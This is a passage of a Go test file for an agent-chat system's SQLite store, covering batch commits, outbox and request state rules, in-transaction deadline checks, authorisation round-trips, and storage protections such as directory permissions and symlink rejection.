		OutboxStates: []store.OutboxState{{ID: "ob-cancel-ack", State: store.OutboxSent, SentSeq: 12}},
	})
	require.NoError(t, err)

	// Unknown outbox ID fails with ErrNotFound.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		OutboxStates: []store.OutboxState{{ID: "does-not-exist", State: store.OutboxSent, SentSeq: 1}},
	})
	require.ErrorIs(t, err, store.ErrNotFound)

	// ThreadPatch new fields + monotonic AttachGen.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ThreadPatch: &store.ThreadPatch{
			Phase:       ptr(agent.PhaseLaunching),
			Offline:     ptr(true),
			PendingKind: ptr("approval"),
			LastLine:    ptr("Running tests..."),
			AttachGen:   ptr(int64(5)),
			RunnerLogID: ptr("log-abc"),
			UpdatedAt:   200,
		},
	})
	require.NoError(t, err)
	// Lower AttachGen must be ignored.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ThreadPatch: &store.ThreadPatch{
			AttachGen: ptr(int64(2)),
			UpdatedAt: 201,
		},
	})
	require.NoError(t, err)
	th, err := s.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, agent.PhaseLaunching, th.Phase)
	require.True(t, th.Offline)
	require.Equal(t, "approval", th.PendingKind)
	require.Equal(t, "Running tests...", th.LastLine)
	require.Equal(t, int64(5), th.AttachGen)
	require.Equal(t, "log-abc", th.RunnerLogID)
}

// TestPrivateStoragePreconditionAndSchemaVersion verifies SHOULD 1 & SHOULD 2:
//   - Existing directory with loose permissions (0755) is rejected at open.
//   - Valid 0700 directory opens cleanly; DB and WAL/SHM sidecar files have no
//     group/other permission bits.
//   - Reopening an upgraded DB preserves data; future user_version is rejected.
func TestPrivateStoragePreconditionAndSchemaVersion(t *testing.T) {
	// Existing directory with mode 0755 must fail OpenSQLite.
	looseDir := filepath.Join(t.TempDir(), "loose")
	require.NoError(t, os.MkdirAll(looseDir, 0o755))
	require.NoError(t, os.Chmod(looseDir, 0o755))
	_, err := openTrusted(filepath.Join(looseDir, "papaya.db"))
	require.Error(t, err)
	require.Contains(t, err.Error(), "0700")

	// Existing directory with mode 0700 succeeds and protects DB + sidecars.
	privDir := filepath.Join(t.TempDir(), "priv")
	require.NoError(t, os.MkdirAll(privDir, 0o700))
	require.NoError(t, os.Chmod(privDir, 0o700))
	dbPath := filepath.Join(privDir, "papaya.db")
	s, err := openTrusted(dbPath)
	require.NoError(t, err)
	require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t1", Owner: "alice", Machine: "m1"}))

	for _, p := range []string{dbPath, dbPath + "-wal", dbPath + "-shm"} {
		info, statErr := os.Lstat(p)
		if os.IsNotExist(statErr) {
			continue
		}
		require.NoError(t, statErr)
		require.Equal(t, os.FileMode(0), info.Mode().Perm()&0o077, "file %s must not be accessible to group/others (mode %04o)", p, info.Mode().Perm())
	}
	require.NoError(t, s.Close())

	// Open-after-upgrade: reopening baseline v1 DB succeeds and keeps data.
	s2, err := openTrusted(dbPath)
	require.NoError(t, err)
	th, err := s2.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, "t1", th.ID)
	require.NoError(t, s2.Close())

	// Incompatible future schema version must be rejected.
	rawDB, err := sql.Open("sqlite", "file:"+dbPath)
	require.NoError(t, err)
	_, err = rawDB.Exec("PRAGMA user_version = 99")
	require.NoError(t, err)
	require.NoError(t, rawDB.Close())

	_, err = openTrusted(dbPath)
	require.Error(t, err)
	require.Contains(t, err.Error(), "unsupported schema version 99")
}

// TestRequestForwardOnlyStatusAndStalePendingRejection verifies B4 BLOCKING 1:
//   - ExpectPending rejects a request that already has an answer/answerer even
//     if its status is still pending.
//   - A stale pending upsert cannot reopen a decided/resolved request.
//   - A second decision attempt after a stale pending upsert is rejected with
//     ErrConflict, leaving exactly one outbox response, one audit decision, and
//     unchanged attribution.
func TestRequestForwardOnlyStatusAndStalePendingRejection(t *testing.T) {
	s, _ := openTestDB(t, "t1")
	base := agent.Request{
		ID:        "q-fwd",
		ThreadID:  "t1",
		Kind:      agent.ReqCommand,
		Status:    agent.ReqPending,
		NativeID:  "nat-fwd",
		Proc:      "p.1",
		Payload:   json.RawMessage(`{"cmd":"make test"}`),
		CreatedAt: 100,
	}
	_, err := s.CommitBatch(ctx, "t1", store.Batch{Requests: []agent.Request{base}})
	require.NoError(t, err)

	// Decision 1: records Answer + AnsweredBy while status stays pending (until
	// delivery is confirmed) OR moves to resolved. First test undecided -> decided-pending:
	decidedPending := base
	decidedPending.Answer = json.RawMessage(`{"decision":"allow"}`)
	decidedPending.AnsweredBy = "alice"
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ExpectPending: []string{"q-fwd"},
		ExpectProc:    "p.1",
		Requests:      []agent.Request{decidedPending},
		Outbox:        []store.OutboxEntry{{ID: "ob-resp-1", Kind: "respond", RequestID: "q-fwd"}},
		Audit:         []store.AuditEntry{{At: 110, Actor: "alice", Action: "request.allow", ThreadID: "t1"}},
	})
	require.NoError(t, err)

	// Even while status is still pending, ExpectPending must reject a second decision
	// because Answer/AnsweredBy are already recorded.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ExpectPending: []string{"q-fwd"},
		ExpectProc:    "p.1",
		Outbox:        []store.OutboxEntry{{ID: "ob-resp-dup-pending"}},
		Audit:         []store.AuditEntry{{At: 115, Actor: "bob", Action: "request.deny", ThreadID: "t1"}},
	})
	require.ErrorIs(t, err, store.ErrConflict)

	// Move to resolved.
	resolved := base
	resolved.Status = agent.ReqResolved
	resolved.ResolvedAt = 120
	_, err = s.CommitBatch(ctx, "t1", store.Batch{Requests: []agent.Request{resolved}})
	require.NoError(t, err)

	// Stale projection tries to set status back to pending -> keeps resolved!
	stalePending := base
	stalePending.Status = agent.ReqPending
	_, err = s.CommitBatch(ctx, "t1", store.Batch{Requests: []agent.Request{stalePending}})
	require.NoError(t, err)

	q, err := s.GetRequest(ctx, "q-fwd")
	require.NoError(t, err)
	require.Equal(t, agent.ReqResolved, q.Status)
	require.Equal(t, "alice", q.AnsweredBy)
	require.JSONEq(t, `{"decision":"allow"}`, string(q.Answer))

	// Attempted second decision after stale pending upsert -> ErrConflict.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ExpectPending: []string{"q-fwd"},
		ExpectProc:    "p.1",
		Outbox:        []store.OutboxEntry{{ID: "ob-resp-2", Kind: "respond", RequestID: "q-fwd"}},
		Audit:         []store.AuditEntry{{At: 130, Actor: "bob", Action: "request.deny", ThreadID: "t1"}},
	})
	require.ErrorIs(t, err, store.ErrConflict)

	// Verify one outbox response, one audit decision, unchanged attribution.
	outs, err := s.ListOutbox(ctx, "t1")
	require.NoError(t, err)
	require.Len(t, outs, 1)
	require.Equal(t, "ob-resp-1", outs[0].ID)

	auds, err := s.ListAudit(ctx, store.AuditFilter{ThreadID: "t1"})
	require.NoError(t, err)
	require.Len(t, auds, 1)
	require.Equal(t, "alice", auds[0].Actor)
}

// TestOutboxInsertPendingOnlyAndSentRequiresPositiveSeq verifies B4 BLOCKING 2:
//   - Inserting an outbox row with non-pending state fails the batch.
//   - Transitioning to sent with SentSeq <= 0 fails the batch and rolls back
//     the receipt and request state in that same batch.
func TestOutboxInsertPendingOnlyAndSentRequiresPositiveSeq(t *testing.T) {
	s, _ := openTestDB(t, "t1")

	// Pre-sent insert must be rejected.
	_, err := s.CommitBatch(ctx, "t1", store.Batch{
		Outbox: []store.OutboxEntry{{ID: "ob-bad-init", State: store.OutboxSent, SentSeq: 5}},
	})
	require.ErrorIs(t, err, store.ErrConflict)

	// Insert pending outbox row + pending request.
	req := agent.Request{
		ID: "q-ob", ThreadID: "t1", Kind: agent.ReqCommand, Status: agent.ReqPending,
		Proc: "p.1", Payload: json.RawMessage(`{"cmd":"pwd"}`), CreatedAt: 10,
	}
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		Requests: []agent.Request{req},
		Outbox:   []store.OutboxEntry{{ID: "ob-1", Kind: "respond", RequestID: "q-ob"}},
	})
	require.NoError(t, err)

	// Attempt transition to sent WITHOUT SentSeq > 0 in a batch that also carries
	// a Receipt and a Request update -> whole batch must roll back!
	reqResolved := req
	reqResolved.Status = agent.ReqResolved
	reqResolved.ResolvedAt = 20
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		Receipt:      &store.Receipt{Principal: "alice", ClientID: "c-rollback", PayloadHash: "h1", ResultJSON: []byte(`{}`)},
		Requests:     []agent.Request{reqResolved},
		OutboxStates: []store.OutboxState{{ID: "ob-1", State: store.OutboxSent, SentSeq: 0}},
	})
	require.ErrorIs(t, err, store.ErrConflict)

	// Receipt must NOT exist and request must still be pending.
	_, found, err := s.GetReceipt(ctx, "alice", "c-rollback")
	require.NoError(t, err)
	require.False(t, found, "rolled-back batch must not persist receipt")

	gotReq, err := s.GetRequest(ctx, "q-ob")
	require.NoError(t, err)
	require.Equal(t, agent.ReqPending, gotReq.Status, "rolled-back batch must not update request")

	// Move to unknown, then attempt unknown -> sent with SentSeq == 0 -> also rejected.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		OutboxStates: []store.OutboxState{{ID: "ob-1", State: store.OutboxUnknown}},
	})
	require.NoError(t, err)
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		OutboxStates: []store.OutboxState{{ID: "ob-1", State: store.OutboxSent, SentSeq: 0}},
	})
	require.ErrorIs(t, err, store.ErrConflict)
}

// TestPreflightRejectsSymlinkLeavesSentinelUntouchedAndEscapedURI verifies B4
// BLOCKING 3 and SHOULD 1:
//   - Pre-existing symlinks at the DB path or sidecar (-wal) path are rejected
//     BEFORE SQLite opens or writes anything, leaving the sentinel target untouched.
//   - A DB path containing URI delimiters ('#', '?', '%', space) round-trips cleanly.
func TestPreflightRejectsSymlinkLeavesSentinelUntouchedAndEscapedURI(t *testing.T) {
	// 1) Pre-existing symlink at DB path -> rejected, sentinel untouched.
	baseDir := t.TempDir()
	privDir := filepath.Join(baseDir, "priv")
	require.NoError(t, os.MkdirAll(privDir, 0o700))
	require.NoError(t, os.Chmod(privDir, 0o700))

	sentinel := filepath.Join(baseDir, "sentinel.txt")
	const sentinelBody = "DO-NOT-TOUCH-SENTINEL"
	require.NoError(t, os.WriteFile(sentinel, []byte(sentinelBody), 0o600))

	dbLink := filepath.Join(privDir, "papaya.db")
	require.NoError(t, os.Symlink(sentinel, dbLink))

	_, err := openTrusted(dbLink)
	require.Error(t, err)
	require.Contains(t, err.Error(), "symlink")
	gotSentinel, err := os.ReadFile(sentinel)
	require.NoError(t, err)
	require.Equal(t, sentinelBody, string(gotSentinel), "sentinel target must be completely untouched")

	// 2) Pre-existing symlink at -wal sidecar path -> rejected, sentinel untouched.
	db2 := filepath.Join(privDir, "papaya2.db")
	require.NoError(t, os.Symlink(sentinel, db2+"-wal"))
	_, err = openTrusted(db2)
	require.Error(t, err)
	require.Contains(t, err.Error(), "symlink")
	gotSentinel, err = os.ReadFile(sentinel)
	require.NoError(t, err)
	require.Equal(t, sentinelBody, string(gotSentinel), "sidecar sentinel target must be completely untouched")

	// 3) URI delimiter path round-trip ('#', '?', '%', space).
	uriDir := filepath.Join(baseDir, "uri priv")
	require.NoError(t, os.MkdirAll(uriDir, 0o700))
	require.NoError(t, os.Chmod(uriDir, 0o700))
	weirdPath := filepath.Join(uriDir, "papaya #1?x=1%20z.db")

	s, err := openTrusted(weirdPath)
	require.NoError(t, err)
	require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t-uri", Owner: "alice", Machine: "m1"}))
	require.NoError(t, s.Close())

	_, err = os.Stat(weirdPath)
	require.NoError(t, err, "exact filename with URI delimiters must exist on disk")

	s2, err := openTrusted(weirdPath)
	require.NoError(t, err)
	defer s2.Close()
	th, err := s2.GetThread(ctx, "t-uri")
	require.NoError(t, err)
	require.Equal(t, "t-uri", th.ID)
}

// Batch.NotAfter is checked by the SQLite store's own clock inside the
// commit's transaction: equal commits, one millisecond later refuses the
// whole batch with ErrExpired (not ErrConflict) and writes nothing, the
// receipt and the outbox row included.
func TestNotAfterIsCheckedInsideTheTransaction(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "db")
	require.NoError(t, os.MkdirAll(dir, 0o700))
	require.NoError(t, os.Chmod(dir, 0o700))
	var mu sync.Mutex
	now := time.UnixMilli(5_000)
	s, err := store.OpenSQLiteWithOptions(filepath.Join(dir, "papaya.db"), store.SQLiteOptions{
		TrustedRoot: filepath.Dir(dir),
		Now:         func() time.Time { mu.Lock(); defer mu.Unlock(); return now },
	})
	require.NoError(t, err)
	t.Cleanup(func() { s.Close() })
	require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t1", Owner: "alice", Machine: "m1", Status: agent.ThreadIdle}))

	batch := func(id string) store.Batch {
		return store.Batch{
			NotAfter: 5_000,
			Items:    []agent.Item{{ID: "i-" + id, Pos: 1, Type: agent.ItemUserMessage, Payload: json.RawMessage(`{}`)}},
			Events:   []agent.Event{{ThreadID: "t1", Kind: agent.EventItem, Payload: json.RawMessage(`{}`)}},
			Outbox:   []store.OutboxEntry{{ID: "ob-" + id, Kind: "respond"}},
			Receipt:  &store.Receipt{Principal: "alice", ClientID: id, PayloadHash: "h", ResultJSON: json.RawMessage(`{"ok":true}`)},
		}
	}
	_, err = s.CommitBatch(ctx, "t1", batch("equal"))
	require.NoError(t, err, "at the deadline")

	mu.Lock()
	now = now.Add(time.Millisecond)
	mu.Unlock()
	before, err := s.GetThread(ctx, "t1")
	require.NoError(t, err)
	_, err = s.CommitBatch(ctx, "t1", batch("late"))
	require.ErrorIs(t, err, store.ErrExpired)
	require.NotErrorIs(t, err, store.ErrConflict)
	_, err = s.GetItem(ctx, "i-late")
	require.ErrorIs(t, err, store.ErrNotFound, "the item was written")
	_, found, err := s.GetReceipt(ctx, "alice", "late")
	require.NoError(t, err)
	require.False(t, found, "the receipt was stored")
	rows, err := s.ListOutbox(ctx, "t1")
	require.NoError(t, err)
	for _, r := range rows {
		require.NotEqual(t, "ob-late", r.ID, "the outbox row was stored")
	}
	after, err := s.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, before.LastSeq, after.LastSeq, "an event was appended")
}

// The deadline crossed INSIDE the transaction (reviews/chat-core-b7-974546e.md
// finding 3): the store's clock reads before the deadline at the first check
// and after it at the second, just before the commit, once every query and
// write of the batch was done. The batch is refused with ErrExpired and none
// of its effects are visible. With both reads before the deadline the same
// batch commits.
func TestNotAfterIsCheckedAgainJustBeforeTheCommit(t *testing.T) {
	for _, c := range []struct {
		name    string
		second  int64 // what the clock reads from its second read on
		expired bool
	}{
		{"crossed between the checks", 5_001, true},
		{"both before the deadline", 5_000, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := filepath.Join(t.TempDir(), "db")
			require.NoError(t, os.MkdirAll(dir, 0o700))
			require.NoError(t, os.Chmod(dir, 0o700))
			var mu sync.Mutex
			reads := 0
			s, err := store.OpenSQLiteWithOptions(filepath.Join(dir, "papaya.db"), store.SQLiteOptions{
				TrustedRoot: filepath.Dir(dir),
				Now: func() time.Time {
					mu.Lock()
					defer mu.Unlock()
					reads++
					if reads == 1 {
						return time.UnixMilli(4_999)
					}
					return time.UnixMilli(c.second)
				},
			})
			require.NoError(t, err)
			t.Cleanup(func() { s.Close() })
			require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t1", Owner: "alice", Machine: "m1", Status: agent.ThreadIdle}))
			// What the batch changes: a pending request it answers and an
			// outbox row it marks sent. Committed with no deadline, so the
			// clock is not read.
			_, err = s.CommitBatch(ctx, "t1", store.Batch{
				Requests: []agent.Request{{ID: "q0", Kind: agent.ReqCommand, Status: agent.ReqPending, Proc: "p1", Payload: json.RawMessage(`{}`)}},
				Outbox:   []store.OutboxEntry{{ID: "o0", Kind: "turn"}},
				Events:   []agent.Event{{Kind: agent.EventRequest, Payload: json.RawMessage(`{}`)}},
			})
			require.NoError(t, err)
			before, err := s.GetThread(ctx, "t1")
			require.NoError(t, err)
			policy, err := s.PolicyVersion(ctx)
			require.NoError(t, err)

			answered := agent.Request{ID: "q0", Kind: agent.ReqCommand, Status: agent.ReqPending, Proc: "p1", Payload: json.RawMessage(`{}`),
				Answer: json.RawMessage(`{"decision":"allow"}`), AnsweredBy: "alice"}
			_, err = s.CommitBatch(ctx, "t1", store.Batch{
				NotAfter:         5_000,
				ExpectPending:    []string{"q0"},
				ExpectProc:       "p1",
				Items:            []agent.Item{{ID: "i1", Pos: 1, Type: agent.ItemUserMessage, Payload: json.RawMessage(`{}`)}},
				Requests:         []agent.Request{answered, {ID: "q1", Kind: agent.ReqCommand, Status: agent.ReqPending, Proc: "p1", Payload: json.RawMessage(`{}`)}},
				Runs:             []agent.Run{{ID: "r1", Ordinal: 1, Status: agent.RunRunning}},
				Events:           []agent.Event{{Kind: agent.EventItem, Payload: json.RawMessage(`{}`)}, {Kind: agent.EventRun, Payload: json.RawMessage(`{}`)}},
				Outbox:           []store.OutboxEntry{{ID: "o1", Kind: "respond"}},
				OutboxStates:     []store.OutboxState{{ID: "o0", State: store.OutboxSent, SentSeq: 3}},
				Receipt:          &store.Receipt{Principal: "alice", ClientID: "c1", PayloadHash: "h", ResultJSON: json.RawMessage(`{"ok":true}`)},
				Audit:            []store.AuditEntry{{Action: "request.allow", ThreadID: "t1", Actor: "alice"}},
				ThreadPatch:      &store.ThreadPatch{Title: ptr("patched"), ActiveRunID: ptr("r1"), UpdatedAt: 77},
				AdvanceRunnerSeq: ptr(int64(9)),
			})
			if !c.expired {
				require.NoError(t, err)
				_, err = s.GetItem(ctx, "i1")
				require.NoError(t, err)
				_, found, err := s.GetReceipt(ctx, "alice", "c1")
				require.NoError(t, err)
				require.True(t, found)
				after, err := s.GetThread(ctx, "t1")
				require.NoError(t, err)
				require.Equal(t, "patched", after.Title)
				require.Equal(t, int64(9), after.RunnerSeq)
				return
			}
			require.ErrorIs(t, err, store.ErrExpired)
			require.NotErrorIs(t, err, store.ErrConflict)
			mu.Lock()
			require.Equal(t, 2, reads, "refused at the second check, after the batch's writes")
			mu.Unlock()

			_, err = s.GetItem(ctx, "i1")
			require.ErrorIs(t, err, store.ErrNotFound, "the item")
			q0, err := s.GetRequest(ctx, "q0")
			require.NoError(t, err)
			require.Empty(t, q0.AnsweredBy, "the answer")
			require.Empty(t, q0.Answer)
			_, err = s.GetRequest(ctx, "q1")
			require.ErrorIs(t, err, store.ErrNotFound, "the new request")
			_, err = s.GetRun(ctx, "r1")
			require.ErrorIs(t, err, store.ErrNotFound, "the run")
			evs, _, err := s.ListEventsAfter(ctx, "t1", before.LastSeq, 100, 1<<20)
			require.NoError(t, err)
			require.Empty(t, evs, "the events")
			rows, err := s.ListOutbox(ctx, "t1")
			require.NoError(t, err)
			require.Len(t, rows, 1, "the new outbox row")
			require.Equal(t, "o0", rows[0].ID)
			require.Equal(t, store.OutboxPending, rows[0].State, "the outbox state change")
			_, found, err := s.GetReceipt(ctx, "alice", "c1")
			require.NoError(t, err)
			require.False(t, found, "the receipt")
			audit, err := s.ListAudit(ctx, store.AuditFilter{ThreadID: "t1"})
			require.NoError(t, err)
			require.Empty(t, audit, "the audit entry")
			after, err := s.GetThread(ctx, "t1")
			require.NoError(t, err)
			require.Equal(t, before, after, "the thread patch, the runner seq and the event seq")
			p, err := s.PolicyVersion(ctx)
			require.NoError(t, err)
			require.Equal(t, policy, p)

			// Nothing was consumed: the event sequence continues where it was.
			ev, err := s.AppendEvent(ctx, agent.Event{ThreadID: "t1", Kind: agent.EventThread})
			require.NoError(t, err)
			require.Equal(t, before.LastSeq+1, ev.Seq)
		})
	}
}

// The authorisation an outbox row was decided under (12 T7) is stored with
// it and read back by PendingOutbox and ListOutbox, after a reopen and after
// a state change; a row written without it reads as authority unknown.
func TestOutboxAuthorityRoundTrip(t *testing.T) {
	s, dbPath := openTestDB(t, "t1")
	person := store.OutboxEntry{
		ID: "o-person", Kind: "respond", RequestID: "q1", Line: []byte(`{}`),
		Authority: store.AuthorityPerson, Policy: 7, Login: "alice", Node: "n-phone", NotAfter: 1234,
	}
	none := store.OutboxEntry{ID: "o-none", Kind: "turn", Line: []byte(`{}`), Authority: store.AuthorityNone, Policy: 7, Login: "bob", Node: "n-desk"}
	bare := store.OutboxEntry{ID: "o-bare", Kind: "init", Line: []byte(`{}`)}
	_, err := s.CommitBatch(ctx, "t1", store.Batch{Outbox: []store.OutboxEntry{person, none, bare}})
	require.NoError(t, err)
	require.NoError(t, s.Close())

	s2, err := openTrusted(dbPath)
	require.NoError(t, err)
	t.Cleanup(func() { s2.Close() })
	check := func(rows []store.OutboxEntry) {
		t.Helper()
		byID := map[string]store.OutboxEntry{}
		for _, r := range rows {
			byID[r.ID] = r
		}
		p := byID["o-person"]
		require.Equal(t, store.AuthorityPerson, p.Authority)
		require.Equal(t, int64(7), p.Policy)
		require.Equal(t, "alice", p.Login)
		require.Equal(t, "n-phone", p.Node)
		require.Equal(t, int64(1234), p.NotAfter)
		n := byID["o-none"]
		require.Equal(t, store.AuthorityNone, n.Authority)
		require.Equal(t, int64(7), n.Policy)
		require.Equal(t, "bob", n.Login)
		require.Zero(t, n.NotAfter)
		b := byID["o-bare"]
		require.Equal(t, store.AuthorityUnknown, b.Authority, "a row written without its authorisation reads as unknown")
		require.Zero(t, b.Policy)
		require.Empty(t, b.Login)
		require.Empty(t, b.Node)
		require.Zero(t, b.NotAfter)
	}
	pending, err := s2.PendingOutbox(ctx, "t1")
	require.NoError(t, err)
	require.Len(t, pending, 3)
	check(pending)

	_, err = s2.CommitBatch(ctx, "t1", store.Batch{OutboxStates: []store.OutboxState{
		{ID: "o-person", State: store.OutboxUndeliverable, Reason: "withdrawn"},
	}})
	require.NoError(t, err)
	all, err := s2.ListOutbox(ctx, "t1")
	require.NoError(t, err)
	require.Len(t, all, 3)
	check(all)
}

// A run keeps the authorisation it was asked for under (agent.Run Decider)
// through a reopen; an update of the run never changes it.
func TestRunDeciderRoundTripAndWriteOnce(t *testing.T) {
	s, dbPath := openTestDB(t, "t1")
	dec := agent.Decider{Authority: store.AuthorityPerson, Policy: 3, Login: "alice", Node: "n-phone", NotAfter: 4321}
	run := agent.Run{ID: "r1", ThreadID: "t1", Ordinal: 1, Status: agent.RunQueued, QueuePos: 1, Decider: dec}
	_, err := s.CommitBatch(ctx, "t1", store.Batch{Runs: []agent.Run{run}})
	require.NoError(t, err)
	require.NoError(t, s.Close())

	s2, err := openTrusted(dbPath)
	require.NoError(t, err)
	t.Cleanup(func() { s2.Close() })
	got, err := s2.GetRun(ctx, "r1")
	require.NoError(t, err)
	require.Equal(t, dec, got.Decider)

	// An update (the run starting) that carries another decider, or none,
	// leaves the stored one.
	run.Status, run.QueuePos, run.Decider = agent.RunStarting, 0, agent.Decider{Authority: store.AuthorityNone}
	_, err = s2.CommitBatch(ctx, "t1", store.Batch{Runs: []agent.Run{run}})
	require.NoError(t, err)
	runs, err := s2.ListRuns(ctx, "t1")
	require.NoError(t, err)
	require.Len(t, runs, 1)
	require.Equal(t, agent.RunStarting, runs[0].Status)
	require.Equal(t, dec, runs[0].Decider)
}

// The sidebar fields and the last running process survive a reopen as the
// thread was created with them and as every patch sets them; a patch that
// leaves one out leaves it alone.
func TestThreadSidebarFieldsRoundTrip(t *testing.T) {
	s, dbPath := openTestDB(t)
	require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t1", Owner: "alice", Machine: "node:n1", MachineName: "desk",
		Status: agent.ThreadIdle, LastRunStatus: agent.RunFailed, LastRunEndedAt: 5}))
	th, err := s.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, "desk", th.MachineName)
	require.Equal(t, agent.RunFailed, th.LastRunStatus)
	require.Equal(t, int64(5), th.LastRunEndedAt)

	_, err = updateThread(t, s, "t1", store.ThreadPatch{
		MachineName: ptr("laptop"), RunnerProc: ptr("run1.2"), ActiveRunStartedAt: ptr(int64(70)),
		LastRunStatus: ptr(string(agent.RunInterrupted)), LastRunEndedAt: ptr(int64(60)),
		AttentionKind: ptr(agent.AttentionNotReady), AttentionText: ptr("Install the agent."),
	})
	require.NoError(t, err)
	require.NoError(t, s.Close())

	s2, err := openTrusted(dbPath)
	require.NoError(t, err)
	t.Cleanup(func() { s2.Close() })
	th, err = s2.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, "laptop", th.MachineName)
	require.Equal(t, "run1.2", th.RunnerProc)
	require.Equal(t, int64(70), th.ActiveRunStartedAt)
	require.Equal(t, agent.RunInterrupted, th.LastRunStatus)
	require.Equal(t, int64(60), th.LastRunEndedAt)
	require.Equal(t, agent.Attention{Kind: agent.AttentionNotReady, Text: "Install the agent."}, th.Attention)

	th, err = updateThread(t, s2, "t1", store.ThreadPatch{Title: ptr("x"), RunnerProc: ptr(""), ActiveRunStartedAt: ptr(int64(0)),
		AttentionKind: ptr(""), AttentionText: ptr("")})
	require.NoError(t, err)
	require.Equal(t, "laptop", th.MachineName)
	require.Empty(t, th.RunnerProc)
	require.Zero(t, th.ActiveRunStartedAt)
	require.Equal(t, agent.RunInterrupted, th.LastRunStatus)
	require.Zero(t, th.Attention)
	list, err := s2.ListThreads(ctx, store.ThreadFilter{})
	require.NoError(t, err)
	require.Len(t, list, 1)
	require.Equal(t, th, list[0], "a listed thread reads as the thread itself")
}

func TestChatSnapshotPagesRuns(t *testing.T) {
	s, _ := openTestDB(t, "t1", "t2")
	var batch store.Batch
	for i := 1; i <= 80; i++ {
		id := fmt.Sprint(i)
		batch.Runs = append(batch.Runs, agent.Run{ID: id, Ordinal: i, Status: agent.RunCompleted, Agent: "claude", Payer: "one"})
		batch.Items = append(batch.Items, agent.Item{ID: "i" + id, RunID: id, Pos: int64(i)})
	}
	batch.Runs[0].Payer = "two"
	batch.Runs[1].Status = agent.RunQueued
	batch.Runs[2].Status = agent.RunWaiting
	_, err := s.CommitBatch(ctx, "t1", batch)
	require.NoError(t, err)
	snap, err := s.ChatSnapshot(ctx, "t1", 40)
	require.NoError(t, err)
	require.Len(t, snap.Items, 40)
	require.Len(t, snap.Runs, 43)
	require.Equal(t, "41", snap.Runs[3].ID)
	items, next, err := s.ListItems(ctx, "t1", 40, snap.HistoryCursor)
	require.NoError(t, err)
	require.Empty(t, next)
	old, err := s.PageRuns(ctx, "t1", items)
	require.NoError(t, err)
	require.Len(t, old, 40)
	require.Equal(t, "40", old[39].ID)
	foreign, err := s.PageRuns(ctx, "t2", items)
	require.NoError(t, err)
	require.Empty(t, foreign)
	full, err := s.Snapshot(ctx, "t1", 40)
	require.NoError(t, err)
	require.Len(t, full.Runs, 80)
}

func TestRecentDialogue(t *testing.T) {
	s, _ := openTestDB(t, "t1", "t2")
	var batch store.Batch
	for i := 1; i <= 41; i++ {
		batch.Items = append(batch.Items, agent.Item{ID: fmt.Sprint(i), Pos: int64(i), Type: agent.ItemCommand})
	}
	for _, n := range []int{0, 1, 39} {
		batch.Items[n].Type = agent.ItemAssistantMessage
		batch.Items[n].Payload = []byte(`{"text":"Ready?"}`)
		batch.Items[n].UpdatedAt = int64(n + 1)
	}
	batch.Items[40].Type = agent.ItemUserMessage
	batch.Items[40].Payload = []byte(`{"text":"Yes"}`)
	_, err := s.CommitBatch(ctx, "t1", batch)
	require.NoError(t, err)
	items, err := s.RecentDialogue(ctx, "t1")
	require.NoError(t, err)
	require.Len(t, items, 3)
	require.Equal(t, int64(2), items[0].UpdatedAt)
	require.Equal(t, int64(40), items[1].UpdatedAt)
	require.JSONEq(t, `{"text":"Ready?"}`, string(items[1].Payload))
	require.Equal(t, agent.ItemUserMessage, items[2].Type)
	require.Empty(t, items[2].Payload)
	other, err := s.RecentDialogue(ctx, "t2")
	require.NoError(t, err)
	require.Empty(t, other)
}

func TestRunStartedAfter(t *testing.T) {
	s, _ := openTestDB(t, "t1", "t2")
	_, err := s.CommitBatch(ctx, "t1", store.Batch{Runs: []agent.Run{
		{ID: "finished", Ordinal: 1, Status: agent.RunCompleted, StartedAt: 100, CompletedAt: 120},
		{ID: "queued", Ordinal: 2, Status: agent.RunQueued, RequestedAt: 150},
	}})
	require.NoError(t, err)
	for _, tc := range []struct {
		thread string
		at     int64
		want   bool
	}{{"t1", 99, true}, {"t1", 100, false}, {"t1", 115, false}, {"t2", 99, false}} {
		found, err := s.RunStartedAfter(ctx, tc.thread, tc.at)
		require.NoError(t, err)
		require.Equal(t, tc.want, found)
	}
}
